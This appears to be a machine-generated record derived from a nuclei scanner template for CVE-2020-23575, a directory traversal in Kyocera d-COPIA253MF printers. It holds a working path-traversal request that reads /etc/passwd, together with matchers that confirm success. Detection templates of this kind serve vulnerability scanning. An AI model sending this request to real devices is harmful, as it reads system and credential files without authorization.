# Slot: ba5fbf38ebf7fbb4
## Domain
security/nuclei/high

## Invariant
Kyocera Printer d-COPIA253MF - Directory Traversal

## Context
tags: cve2020, cve, printer, iot, lfi, edb, kyocera, vkev, intrusive, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2020/CVE-2020-23575.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wlmeng/../../../../../../../../../../../etc/passwd%00index.htm']

## Gate
- regex part=body values=['root:.*:0:0:', 'bin:.*:1:1'] cond=or
- status part=body values=[200] cond=or

## Embedding
5OD4DRDr/hnwCBHtCfkP/wICCQIhABD3/hMB+/3ODusE/RUA7f4M+gwB5f3+8vsJB/oTAvP7BPcR/AsEEBzHIQcIAun2DPz+/hgPC//w7PXxCwL6+Az1GA/8//wiCfP7Fvb8f+8DAQYGCwD0/AAY9SPpAPsJBQIZCfkRABEBBBMICvQK+wUDBP7+BQQEDgkBBxfx/gftBBfuIe39Cg4AFPbz5Db1y/0S9fkI/QH46P/2FQcT6/zy9RsC5gMHAfL9/An+4fkQAu0hDgEh4enu4/7rAwER/eYB8BwSCvj36pL59A/l6v78CvYUAvDi+gIc9vYP8/bm/QETMvIJ+Qoh/u0W9/kGBPj0FPDtEOX8CxoQ+BD9FBT2+v0H6AwB+PgK+wPzKfINIfz6CQPxCPvxBAL7//gVCAEIAv8F8AkR8Jv+CP3zDwzm+vz/BO8JChog9Qb79fMw9+vy8RQIBPD8GgAPCfgE/eEAB/v7Bu729QQJ++3mAR0RB/X1AAf2CQv3

## Metadata
- source: marked
- severity: high
